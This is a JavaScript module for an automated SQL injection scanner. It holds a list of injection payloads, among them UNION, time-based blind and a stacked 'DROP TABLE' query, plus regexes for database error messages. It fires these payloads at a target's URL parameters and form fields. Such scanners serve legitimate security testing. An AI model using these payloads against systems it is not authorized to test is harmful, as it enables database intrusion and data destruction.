const { fetchPage, makeResult, logRequest } = require('./utils');

const SQL_PAYLOADS = [
    // Error-based
    { p: "'", n: 'Single Quote' }, { p: "''", n: 'Double Single Quote' },
    { p: '"', n: 'Double Quote' }, { p: '`', n: 'Backtick' },
    { p: "' OR '1'='1", n: 'OR True' }, { p: "\" OR \"1\"=\"1", n: 'DQ OR True' },
    { p: "' OR 1=1--", n: 'OR 1=1 Comment' }, { p: "' OR 1=1#", n: 'OR 1=1 Hash' },
    { p: "') OR ('1'='1", n: 'Paren OR True' }, { p: "')) OR (('1'='1", n: 'Dbl Paren OR' },
    // UNION-based
    { p: "' UNION SELECT NULL--", n: 'UNION 1 col' },
    { p: "' UNION SELECT NULL,NULL--", n: 'UNION 2 col' },
    { p: "' UNION SELECT NULL,NULL,NULL--", n: 'UNION 3 col' },
    { p: "' UNION SELECT NULL,NULL,NULL,NULL--", n: 'UNION 4 col' },
    { p: "' UNION SELECT NULL,NULL,NULL,NULL,NULL--", n: 'UNION 5 col' },
    { p: "1 UNION ALL SELECT 1,2,3,4,5--", n: 'UNION ALL 5' },
    // Boolean-based blind
    { p: "' AND 1=1--", n: 'AND True' }, { p: "' AND 1=2--", n: 'AND False' },
    { p: "' AND 'a'='a", n: 'AND Str True' }, { p: "' AND 'a'='b", n: 'AND Str False' },
    { p: "1 AND 1=1", n: 'Int AND True' }, { p: "1 AND 1=2", n: 'Int AND False' },
    // Time-based blind
    { p: "'; WAITFOR DELAY '0:0:5'--", n: 'TimeBased MSSQL', time: true },
    { p: "' AND SLEEP(5)--", n: 'TimeBased MySQL', time: true },
    { p: "'; SELECT pg_sleep(5)--", n: 'TimeBased PG', time: true },
    { p: "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--", n: 'SubQ Sleep', time: true },
    // Stacked queries
    { p: "'; DROP TABLE--", n: 'Stacked Drop(safe)' },
    { p: "'; SELECT 1--", n: 'Stacked Select' },
    // Encoding bypass
    { p: "%27 OR 1=1--", n: 'URL Encoded Quote' },
    { p: "' %4fR 1=1--", n: 'Mixed Encoding' },
    { p: "' /*!OR*/ 1=1--", n: 'MySQL Comment Bypass' }
];

const SQL_ERRORS = [
    /SQL syntax/i, /mysql_fetch/i, /mysql_num_rows/i, /mysql_query/i,
    /pg_query/i, /pg_exec/i, /PostgreSQL.*ERROR/i,
    /ORA-\d{5}/i, /Oracle.*error/i,
    /Microsoft OLE DB/i, /ODBC SQL Server/i, /SQLServer JDBC/i,
    /Unclosed quotation mark/i, /quoted string not properly terminated/i,
    /sqlite_/i, /SQLite3::/i, /SQLite.*error/i,
    /Warning.*mysql/i, /valid MySQL result/i,
    /supplied argument is not a valid/i,
    /You have an error in your SQL/i,
    /com\.mysql\.jdbc/i, /org\.postgresql/i,
    /near ".*": syntax error/i,
    /SQLSTATE\[/i, /PDOException/i,
    /java\.sql\.SQLException/i, /javax\.persistence/i,
    /Hibernate/i, /NHibernate/i,
    /System\.Data\.SqlClient/i, /System\.Data\.OleDb/i
];

async function scanSQLi(targetUrl, crawlData) {
    const results = [];
    results._requestLog = [];
    const parsed = new URL(targetUrl);
    const urlParams = [...parsed.searchParams.entries()];

    // Collect all testable params from URL + crawled forms
    const testTargets = [];
    if (urlParams.length > 0) {
        for (const [key] of urlParams) testTargets.push({ type: 'url', key, baseUrl: targetUrl });
    }
    if (crawlData && crawlData.forms) {
        for (const form of crawlData.forms.slice(0, 5)) {
            for (const inp of form.inputs) {
                if (['submit', 'button', 'image', 'file', 'hidden', 'checkbox', 'radio'].includes(inp.type)) continue;
                testTargets.push({ type: 'form', key: inp.name, form });
            }
        }
    }
    if (crawlData && crawlData.params) {
        // Try discovered params on the base URL too
        for (const p of crawlData.params) {
            if (!urlParams.find(([k]) => k === p)) testTargets.push({ type: 'discovered', key: p, baseUrl: targetUrl });
        }
    }

    if (testTargets.length === 0) {
        results.push(makeResult('sqli', 'No parameters to test', 'info', 'No URL params or forms found. Provide URL with ?param=value'));
        return results;
    }

    // Helper: ignore SPA shell/canonical artifacts
    function isSPAArtifact(body) {
        return /window\.__INITIAL_STATE__|canonical|react-root|spa-shell|404|error/i.test(body);
    }

    const testedKeys = new Set();
    for (const target of testTargets.slice(0, 15)) {
        const tk = `${target.type}:${target.key}`;
        if (testedKeys.has(tk)) continue;
        testedKeys.add(tk);

        let foundVuln = false;
        let booleanResults = {};  // Store AND True/False response lengths for comparison

        // Get baseline response for boolean comparison
        let baselineLength = 0;
        let baselineBody = '';
        try {
            const baseRes = await fetchPage(target.baseUrl || target.form.action);
            baselineBody = typeof baseRes.data === 'string' ? baseRes.data : '';
            baselineLength = baselineBody.length;
        } catch { }

        for (const { p, n, time } of SQL_PAYLOADS) {
            if (foundVuln && !time) continue; // Skip non-time payloads after finding vuln

            try {
                let res;
                if (target.type === 'form' && target.form.method === 'POST') {
                    const data = {};
                    target.form.inputs.forEach(inp => { data[inp.name] = inp.value || 'test'; });
                    data[target.key] = p;
                    res = await fetchPage(target.form.action, { method: 'POST', data, timeout: time ? 12000 : 8000 });
                } else {
                    const testUrl = new URL(target.baseUrl || targetUrl);
                    testUrl.searchParams.set(target.key, p);
                    res = await fetchPage(testUrl.toString(), { timeout: time ? 12000 : 8000 });
                }

                results._requestLog.push(logRequest(target.type === 'form' ? 'POST' : 'GET', target.baseUrl || target.form.action, res.status, res._elapsed, `sqli:${n}`));
                const body = typeof res.data === 'string' ? res.data : '';

                // Ignore if response matches baseline or is SPA artifact
                if (body === baselineBody || isSPAArtifact(body)) continue;

                // Check for SQL errors
                for (const errPat of SQL_ERRORS) {
                    if (errPat.test(body)) {
                        results.push(makeResult('sqli', `SQL Error: ${target.key} (${n})`, 'critical',
                            `Param "${target.key}" triggered: ${errPat.source}`, { parameter: target.key, payload: n, type: target.type }));
                        foundVuln = true;
                        break;
                    }
                }

                // Boolean-based: store True/False lengths and compare pairs
                if (n.includes('AND True') || n.includes('AND Str True') || n.includes('Int AND True')) {
                    booleanResults.trueLen = body.length;
                    booleanResults.trueName = n;
                }
                if (n.includes('AND False') || n.includes('AND Str False') || n.includes('Int AND False')) {
                    booleanResults.falseLen = body.length;
                    booleanResults.falseName = n;
                    // Compare True vs False after we have both
                    if (booleanResults.trueLen !== undefined) {
                        const diff = Math.abs(booleanResults.trueLen - booleanResults.falseLen);
                        // Require significant difference (>100) to avoid SPA artifacts
                        if (diff > 100) {
                            results.push(makeResult('sqli', `Boolean Blind: ${target.key}`, 'high',
                                `AND True (${booleanResults.trueLen} chars) vs AND False (${booleanResults.falseLen} chars) differ by ${diff}.`, { parameter: target.key, diff }));
                        }
                    }
                }

                // Time-based: check if response was slow
                if (time && res._elapsed > 4500) {
                    results.push(makeResult('sqli', `Time-Based Blind: ${target.key} (${n})`, 'critical',
                        `Response took ${res._elapsed}ms (expected <1000ms). Strong indicator of SQL injection.`, { parameter: target.key, elapsed: res._elapsed }));
                    foundVuln = true;
                }

            } catch (err) {
                if (time && err.code === 'ECONNABORTED') {
                    results.push(makeResult('sqli', `Timeout→ Time-Based SQLi: ${target.key}`, 'high',
                        `Parameter "${target.key}" with "${n}" caused a timeout.`, { parameter: target.key, payload: n }));
                }
            }
        }
    }

    if (results.filter(r => r.severity && r.severity !== 'info').length === 0) {
        results.push(makeResult('sqli', `No SQLi in ${testedKeys.size} param(s)`, 'info', `Tested ${SQL_PAYLOADS.length} payloads each.`));
    }
    return results;
}
module.exports = { scanSQLi };
